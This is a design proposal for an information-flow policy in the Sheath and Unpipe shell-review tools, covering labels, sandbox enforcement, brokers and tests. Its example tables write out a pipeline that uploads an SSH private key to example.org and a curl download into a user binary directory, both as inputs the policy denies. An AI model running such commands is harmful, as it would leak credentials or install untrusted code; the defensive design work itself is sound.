# Information flow policy for Sheath and Unpipe

**Proposal for review.** Start by protecting two things independently. Keep credentials out of ordinary processes, and keep ordinary processes from changing executable code. Then check where information could go after an allowed read. Only Sheath's supervisor can grant authority. Unpipe explains the same policy against a hypothetical execution.

## Implemented today

Both `sheath analyze` and Unpipe provide **review-only** flow findings. A
`deny` decision describes the proposed policy. It does not block a launch,
change approval prompts or install sandbox rules.

| Static review input | Critical finding |
|---|---|
| `cat ~/.ssh/id_ed25519_example \| curl -T - https://example.org` | Confidentiality. The network accepts no `ssh:personal` data. |
| `curl https://example.org/tool > ~/.local/bin/tool` | Integrity. Network bytes lack the required `user-install` assurance. |

The [shared walker](../src/analysis/review/flow/information.rs) checks typed
effects against [lexical resource rules](../src/analysis/flow_policy.rs).
Labels follow modeled pipes, arguments, substitutions, simulated file
versions and conditional dependencies within one review. An ordinary staging
file carries no install assurance. Neither a checksum nor `chmod` grants one.
Unknown inputs can produce an incomplete finding alongside a known conflict.

The review models declared effects only. It cannot establish filesystem
identity, inspect hidden process behavior, prove all control dependencies or
track writes across sessions. The supervisor and broker sections below
describe future enforcement. See [report fields](UNIFIED_ANALYSIS.md#version-1-report)
and [cross-mode tests](../tests/transfers.rs).

## The decision that changes the design

Consider a tool that legitimately reads an SSH private key. Can it pipe its output to an upload client? A read permission alone cannot answer that question.

| Request | Recommended decision | Reason |
|---|---|---|
| `cat ~/.ssh/id_ed25519` | Deny read | Even a genuine system `cat` has no key clearance. |
| Designated key reader writes the key back | Deny mutation | Clearance grants no authority to change credentials. |
| Designated key reader pipes bytes to a public network client | Deny the pipeline before either stage starts | Output may contain key material. The client and destination lack clearance. |
| `ls /usr/bin` | Permit the metadata request within an approved sandbox | Public names, no mutation. |
| `curl https://example.org/tool > ~/.local/bin/tool` | Deny before opening the redirect | Missing install authority and no independent assurance about the bytes. |
| Same download to an isolated staging file | Eligible for ordinary network and write review | A staged artifact remains untrusted, even after `chmod +x`. |
| Approved installer publishes one independently verified artifact | Permit only through a restricted install operation | Exact artifact, destination, allowed mode and caller are bound together. |

“Permit” here means the flow check passed. Normal approval, operating system permissions and sandbox checks still apply. Examples are test inputs, never instructions to run installers.

## What carries over from the papers

[Cocoon, §§3–4](https://arxiv.org/pdf/2311.00097) ([published version](https://doi.org/10.1145/3649817)) associates secrets with static labels, restricts effects inside secret blocks and makes releases explicit trusted operations. The useful shell analogue is a computation with constrained outputs. A checksum, encoding or boolean comparison can still disclose something about its input.

[Carapace, §§2, 4–5](https://mdbond.github.io/carapace-oopsla-2025.pdf) adds integrity, runtime tags and principal-specific authority to release or endorse information. Its gradebook example separates authority to propose a value from authority to accept it. In Sheath, a downloader may propose bytes. A distinct trusted installer may accept those exact bytes under a local policy.

The papers control code inside participating Rust programs. Sheath controls a launch boundary. Treat every opaque process and its descendants as capable of copying any readable input to any reachable output, including control-dependent outputs. No macros, compiler changes or assumptions about a child's language. This trades precision for a smaller trusted computing base.

**Scope of a guarantee.** Protect modeled resources against descendants launched under a verified enforcement plan. Trust the supervisor, its policy store, enforcement backend, OS and narrowly audited brokers. Exclude unrelated processes outside Sheath, compromised trusted components, physical attacks, timing, resource exhaustion and termination channels. Model visible exit status even though termination itself remains out of scope. Never claim whole-system noninterference or protection for an unconfined launch.

## 1. Describe resources and principals separately

A resource has a confidentiality label, a minimum integrity requirement for mutations, and an access policy. Data has a confidentiality label and evidence of integrity. A principal has a clearance and specific capabilities. These are different facts.

| Resource | Confidentiality tags | Required integrity for change | Ordinary default |
|---|---|---|---|
| SSH private material | `ssh:personal` | `key-admin` | No read, list, metadata inspection or mutation |
| API credential | `api:project-a` | `credential-admin` | Omit from environment, argv, previews and history |
| System executable roots | empty | `system-release` | Public reads, no mutation |
| User executable roots | empty | `user-install` | Public reads, no mutation |
| Sheath policy, startup files, launcher and profiles | Depends on content | `policy-admin` | No child mutation |
| Fresh download | empty unless source or request is private | No assurance on received bytes | Isolated staging only |

Empty confidentiality means no secrecy restriction from this policy. It never grants access. A protected directory does not prove that its current contents are trustworthy. Existing executables need a trusted baseline or independent identity check. A directory writable by another process is insufficient evidence.

Use finite tag sets, including runtime identities such as a particular project or key. Give tags separate namespaces. Two private projects need not trust each other.

```text
data may flow to sink when
    data.secrecy ⊆ sink.allowed_secrecy
    sink.required_integrity ⊆ data.integrity

combine inputs
    secrecy   = union of input secrecy
    integrity = intersection of input integrity
```

This is the label composition in [Carapace §2.2](https://mdbond.github.io/carapace-oopsla-2025.pdf#page=3). Include the program's own assurance, control dependencies, configuration and destination selection. An opaque program with no integrity evidence contributes the empty integrity set. An unresolved input has unknown secrecy and no positive assurance. Represent unknown explicitly. It cannot pass an ordinary sink check. A missing graph edge must never act like an empty input set.

Apply **both** checks below.

1. **Authority.** The principal must have the operation on that resource. For reads it must also have clearance for all tags. For mutations it must hold the specific write, append, replace, remove or metadata privilege. A trusted reader cannot rotate a key.
2. **Flow.** All inputs that can affect a sink must satisfy its labels. Include the decision to create, truncate or delete a file even if no bytes are written. Deleting a binary requires an authorized decision, with no payload to verify.

A principal is a verified execution identity under a specific configuration. A basename, role, sandbox profile name, PATH origin or script-supplied string cannot confer clearance. Bind a privileged identity to a pinned executable or verified signer and approved invocation, including interpreter, plugins, startup configuration and helper behavior. If those dependencies cannot be constrained, use a dedicated broker or deny the exception.

### Illustrative policy extension

Proposed syntax only. Keep command intent in the existing `[[when]]` rules. Put mandatory policy and privileged identities in a separately protected store. This example deliberately contains no blanket exception for `ssh`, Git or package managers.

```toml
[flow]
mode = "enforce"
child_env = ["LANG", "TERM"]

[[flow.resource]]
id = "personal-ssh"
trees = ["~/.ssh"]
secrecy = ["ssh:personal"]
requires = ["key-admin"]
deny = ["read", "mutate"]

[[flow.resource]]
id = "project-token"
env = ["PROJECT_API_TOKEN"]
secrecy = ["api:project-a"]
requires = ["credential-admin"]
deny = ["read", "mutate"]

[[flow.resource]]
id = "system-tools"
trees = ["/bin", "/sbin", "/usr/bin", "/usr/sbin"]
secrecy = []
requires = ["system-release"]
deny = ["mutate"]

[[flow.resource]]
id = "user-tools"
trees = ["~/.local/bin", "~/.cargo/bin", "/opt/homebrew/bin"]
secrecy = []
requires = ["user-install"]
deny = ["mutate"]

[[flow.exception]]
principal = "personal-key-broker"
resource = "personal-ssh"
operation = "read_file"
exact = "~/.ssh/id_ed25519"
clearance = ["ssh:personal"]
```

The named broker must already exist in the protected identity registry. Reject dangling identities, unsupported operations and attempts to relax unrelated denials. The file exception includes only the minimum traversal needed to access that file. It does not open the directory to listing. If the backend cannot express this distinction, keep the deny. Mutating a child's private copy of an environment variable does not change the parent secret store.

Merge overlapping resource rules by unioning secrecy tags, required assurances and denials. A specific exception discharges only its named denial. Other matches remain in force. User configuration can add protections. Privilege increases require a separate trusted policy update. Do not automatically reinterpret every existing `protected` prompt as a secret, or every `user_dirs` entry as a trusted identity. Classify actual PATH roots, executable targets, writable ancestors and loaded libraries independently. Include policy files, startup scripts and directories where new executable names can be planted.

## 2. Compute two answers from the same facts

**Intent analysis** answers what the command appears to do. **Confinement analysis** answers what the launched process could do under the effective sandbox. A safe-looking command can still receive an unsafe sandbox.

```text
shared effects + provenance + control edges
                  |
       pure flow evaluation
           /               \
  redacted findings     concrete obligations
  all review modes              |
                      backend capability check
                                |
                       sealed launch or refusal
```

Use [typed effects](../src/analysis/mod.rs), [value provenance](../src/analysis/value.rs) and [operations](../src/analysis/report.rs) from the [unified analysis](UNIFIED_ANALYSIS.md). Add a pure `src/analysis/flow_policy.rs` with label joins, resource matching over supplied facts and flow checking. Keep filesystem identity, policy loading, prompts and process creation outside it.

| Proposed fact | Meaning |
|---|---|
| `ResourceId` | File object and namespace slot, environment key, pipe end, stream, endpoint, process status or broker handle |
| `FlowEdge` | Source and destination IDs, operation ID, data or control dependence, certainty and evidence IDs |
| `FlowFinding` | Confidentiality, integrity, missing authority or incomplete evidence, with resource rule and a short witness path |
| `Obligations` | Allowed reads, mutations, endpoints, descriptors, child environment and required isolation boundaries |
| `EffectiveDomain` | Backend-specific upper bound on all powers available to one process group, including default and inherited powers |

Track labels in a side table keyed by provenance and operation IDs. Add resource versions and output nodes when an effect has no value record. The current graph records transformations but cannot alone say which sink received a value. Carry edges before presentation, redaction, truncation or action deduplication. Keep raw keys, token values and private filenames out of serialized evidence. Do not reconstruct a launch from report JSON.

### Walk a command or script

1. Seed labels from policy, source trust and caller observations. Treat a downloaded script as an untrusted control input. Use normalized lexical paths in Unpipe. Never stat a path supplied by a reviewed script. Concrete planning can supply verified identities.
2. Connect file reads, metadata, argv, expansions, environment, stdin and inherited handles to the computation. Connect outputs to pipes, stderr, terminal, network, files, children and exit status. Include shell-opened redirects, even if a command fails.
3. Pass data through substitutions, variables, functions, wrappers and filters. For a branch, join the condition's labels into a control label for both arms. Include whether a command runs, which filename it chooses and what becomes visible through `$?`, prompts and errors. Merge possible outcomes conservatively.
4. Track files by version. A read sees prior possible writes, appends preserve prior data, and moves carry the source label to the new name. Model both source removal and destination replacement. Preserve old versions across uncertain branches. Bound graph growth and nested traversal.
5. Check every sink. Preserve the distinction between a possible effect and a conditional branch. Report definite conflicts, possible conflicts and unknown coverage separately. A truncated graph cannot justify a privilege increase. Never infer that a check in an installer actually succeeded.

Example review of a hypothetical installer, with no secret bytes in the report:

```text
DENY  confidentiality   personal-ssh → network
  line 4   read private key → stdout → pipe → HTTP request body
  Missing read clearance and public release authority

DENY  integrity         user-tools
  line 9   remote response → staging file → rename into executable directory
  Missing user-install evidence and destination-specific install authority

POSSIBLE  confidentiality   project-token → network
  line 15  secret-dependent exit status → conditional request
```

A blocked read can still have a downstream witness. Label that path hypothetical. Show separate fields for inferred intent, policy decision, and actual enforcement status. Unpipe always reports review-only. A simulated platform selects analysis facts, never execution authority.

### Persistent state and implicit channels

Do not depend on remembering every previous command. For a first release, prohibit secret-derived writes to ordinary files, including scratch files that another process could open. Allow private temporary storage only inside an isolated domain that is destroyed before reuse. Across launches, assume ordinary writable files have no integrity evidence. Persistent private output needs a protected store that enforces labels across rename, hard links, copies, restarts and non-Sheath writers.

The REPL itself is a principal. Preflight variable references and glob roots before expansion, directory listing, completion or printing an error. Deny sensitive expansion into argv by default. Filter inputs to history before adding them to Rustyline, including rejected lines, replay and hints. Disable persistence when safety is uncertain. Literal pasted credentials cannot be identified reliably, so strict sessions should default to no raw history. Treat terminal echo and existing scrollback as separate limits.

A secret-dependent status must not control a public command, change the public prompt or become a public shell variable. In the first release, reject secret-bearing conditions and parent-shell state changes unless an explicit trusted operation returns a permitted result. Keep labels with state across commands or refuse the state update. An agent socket is authority to request operations even without key bytes.

## 3. Authorize a concrete launch

The supervisor must constrain even a binary that lies about its behavior. A command decoder can suggest a narrower grant. It cannot certify that a process will use only those permissions.

```text
requested = concrete effects + explicit, bounded runtime dependencies
ceiling   = principal rights ∩ mandatory policy ∩ session limits
grant     = requested ∩ ceiling

reject if a required operation is forbidden
reject if the backend cannot bound effective authority within grant
reject if any reachable source → sink pair violates flow policy
otherwise apply normal approval rules to the exact surviving plan
```

Represent permissions as resource-specific operations, not names alone. A runtime dependency might be read-only access to an approved runtime and its loader. A broader working directory must be independently authorized, explained and included in the flow check. Never silently widen a file grant to a directory or an append grant to arbitrary writes.

For each isolation domain, join every **available** source, even when absent from inferred arguments. Require each reachable sink to accept that combined label and each descendant to stay within the parent's authority. Propagate across pipes to a fixed point, including reverse or bidirectional channels where present. A source becoming reachable after a dynamic grant requires rechecking before that grant. Disable unmediated runtime expansion of privileges.

**Example.** A program with possible key access and unrestricted stderr already has a potential leak, even with no network. Removing an explicit `curl` stage cannot cure it. Close or mediate stderr, deny key access, or refuse the launch. The terminal is a sink with its own audience. An interactive session is not automatically a private display.

### Where the existing implementation changes

| Current boundary | Required behavior in enforced mode |
|---|---|
| [Planner](../src/plan.rs) and [policy](../src/policy.rs) | Retain mandatory baseline effects and child facts when local classification overrides a rule. Existing detector findings alone cannot reconstruct discarded edges. Preserve frozen argv, original spelling and bound executable identity separately. |
| [REPL](../src/repl.rs) | Apply mandatory checks before history, sensitive expansion, host-side reads or network review. Keep pipe interception ahead of execution. Check builtins, redirects and manual launch paths too. Revalidate after a picker change. |
| [Launcher](../src/sandbox.rs) | Replace forwarding every exported variable after `env_clear()` with a minimal constructed environment. Use controlled PATH and loader settings. Close inherited descriptors except explicitly bound ones. Give the launcher and worker separate, minimal needs. |
| [Pipeline worker](../src/sandbox.rs) | A single sandbox around the Brush worker grants one shared authority set. Treat the worker and every stage as one domain. If a privilege would reach an unauthorized member, refuse the pipeline. |
| [Unpipe resolution](../src/unpipe/resolution.rs) | Check user-requested fetches, resolver inputs, redirects, caches and diffs as supervisor operations. An approved URL authorizes a specific request only. Do not send derived secrets in URLs, headers, DNS names or request selection. Keep resolved responses untrusted. |

A single worker cannot safely combine a key reader's clearance with an uploader's network access. Start with that refusal. Later, launch separate sibling domains from the supervisor with dedicated one-way pipes. Recheck each edge. Isolation alone cannot make a secret-bearing pipe safe for a public uploader. No nested sandbox requirement.

### Backend contract

Keep nono as the preferred enforcement provider. Have a versioned adapter load a vetted profile and compute a conservative upper bound for its effective privileges, including inherited defaults, arguments and runtime delegation. Validate the launcher, profile and executable actually used. If a backend cannot demonstrate a required restriction, return `Unsupported`. A successful process exit is insufficient evidence.

- Sheath currently adds `--allow-cwd`. Include its full reach in the calculation. If it intersects protected roots or their replacement paths, narrow it using a supported profile or refuse. Account for sockets and agents separately. [Nono's CLI documentation](https://www.nono.sh/docs/cli/usage/flags) distinguishes network filtering from Linux pathname Unix socket mediation. Validate the installed version before relying on specific features.
- The current Seatbelt profile starts with `(allow default)` and adds filesystem denials. It cannot by itself demonstrate isolation of all outputs or exact per-file grants. Permit fallback only when it satisfies every obligation of the requested plan. Never silently degrade to a weaker backend.
- Preopened descriptors need their own policy. For example, [Linux Landlock documents that preexisting open files are outside its filesystem restrictions](https://docs.kernel.org/userspace-api/landlock.html). Include inherited stdin, terminal, worker control channel, log targets and process interactions in the review. A child must not inherit the supervisor's control handles.

In strict mode, a sandbox route can skip an ordinary prompt only after all mandatory checks succeed. `y`, `U`, direct `nono`, custom backend arguments, builtins and the picker cannot bypass a denial. Reject unsandboxed external execution in that mode. Provide a visibly separate compatibility mode if needed. This intentionally changes the current escape hatch only when enforcement is enabled.

### Binding and mutation

Validate the reviewed file object **and** the directory entry that names it. Protect deletion, replacement, rename, shell redirection, symlink changes, hard-link aliases, permission changes, executable search order and writable ancestors. Treat a protected invocation via an alternate path as the same authority question. Check both lexical and physical aliases. Canonicalization during preview alone cannot prevent a later swap.

Use stable handles and constrained directory-relative operations where supported, or a trusted broker with equivalent guarantees. Never open a write redirect with truncation before authorization. Do not grant a helper general directory write access to publish one file. If an alias, mount, executable lookup or race cannot be bounded by the backend, withhold the privileged operation. Re-resolving a basename inside the launcher is insufficient for privileged identity.

A Rust API can enforce the order of checks inside Sheath:

```rust
// Proposed types. Only the supervisor constructs an AuthorizedLaunch.
fn evaluate(facts: &FlowFacts, rules: &FlowRules) -> Assessment;
fn authorize(plan: FrozenPlan, policy: &PolicySnapshot,
             backend: &BackendContract) -> Result<PendingLaunch, Denial>;
fn approve(pending: PendingLaunch, consent: Consent)
    -> Result<AuthorizedLaunch, Denial>;
fn launch(approved: AuthorizedLaunch) -> Result<ExitStatus, LaunchError>;
```

Keep constructors private. Consume a launch once. Bind the executable, argv, directory, environment, descriptors, redirect targets, policy version and backend configuration to the same plan. Changing any invalidates approval. Recheck identity at use or rely on a stable binding. The supervisor computes authority from live facts. A deserialized report, prompt answer or supplied profile cannot construct an authorized launch.

## 4. Make exceptions small and auditable

**Declassification** permits a particular result to cross a confidentiality boundary. **Endorsement** supplies a particular integrity assurance after an authorized check. Neither grants the other, and neither implies general access.

| Use case | Narrow trusted operation | Remains forbidden |
|---|---|---|
| SSH authentication | A broker performs a protocol-specific operation for an approved peer and purpose. Release only the authorized protocol result. | Raw key access by arbitrary SSH helpers, unrestricted signing, forwarding the agent, key changes |
| API authentication | A broker injects a scoped credential into an approved request after binding destination, method, path and redirect behavior. | Passing a token through general argv or environment, forwarding to another origin, treating responses as public by default |
| Install a tool | A trusted verifier checks exact staged bytes against independently authorized release evidence. The installer checks target, mode, version and approval before publishing that same object. | General writes to PATH, approving arbitrary future versions, trusting a checksum supplied by the same untrusted script |

The first enforceable version should have **no general-purpose declassify or endorse command**. Build one broker only when its contract and tests exist. For installation, an administrator may separately authorize an exact artifact and destination. A signature establishes the configured publisher claim, never general software safety. Keep explicit write authorization separate. Record policy ID, principal ID, outcome, operation and opaque resource ID. Avoid secret contents, full command lines and private URL parameters. Protect the audit log against modification and restrict who can see the event itself.

## 5. Delivery and acceptance

1. **Report only.** Add the pure flow evaluator and redacted evidence to both review modes. Preserve the current execution path. Compare matching concrete and symbolic cases after normalizing host facts. Mark unsupported operations and incomplete graphs explicitly.
2. **Mandatory resource protection.** Gate pre-expansion, history, environment inheritance, builtins, supervisor I/O and protected mutations. Verify actual backend coverage on each supported platform. Advertise resource protection only for tested boundaries.
3. **Constrained domains.** Require effective-source and effective-sink checks. Reject incompatible shared workers, unbounded channels and unavailable backends. Keep all raw secret access disabled until those checks cover the entire domain.
4. **Scoped exceptions.** Add an exact-artifact installer first. Consider credential brokers and separate pipeline domains after independent review. Enable enforcement by default only when the documented coverage is real.

| Test fixture | Pass condition |
|---|---|
| Private input through `base64`, substitution, a temp file or a conditional request | Same confidentiality witness survives each transformation. No secret bytes appear in reports, history, errors or child argv. |
| Tool with an innocent name attempts an undeclared credential read or binary mutation | Real sandbox denies it even when the decoder predicts only a read. Include aliases, replacement, parent rename, metadata and preopened descriptors. |
| Cleared reader and uploader, separately and in one worker | Refuse shared privilege. Also refuse a cross-domain pipe whose recipient lacks clearance. |
| Malicious local role, automatic route, manual launcher, picker, `U` or unsupported backend | Mandatory denial remains in force. No child starts and no destination is truncated. |
| Download, matching script checksum, explicit artifact approval and later file swap | No implicit endorsement. Only the approved unchanged artifact can be published at its approved destination. |
| Missing target, unresolved option, simulated host or graph budget exhaustion | Preserve known effects. Show uncertainty and withhold any authority that depends on missing evidence. |

Use synthetic canaries and disposable roots for live tests. Test observed denials as well as planned grants. A fake launcher can check argv and prompt ordering but cannot establish confinement. For changes to analysis, policies or review output, run `python3 reference/runner.py check` before and after the work, inspect affected installer diffs and follow the [regression procedure](../reference/README.md). Never run installer fixtures.
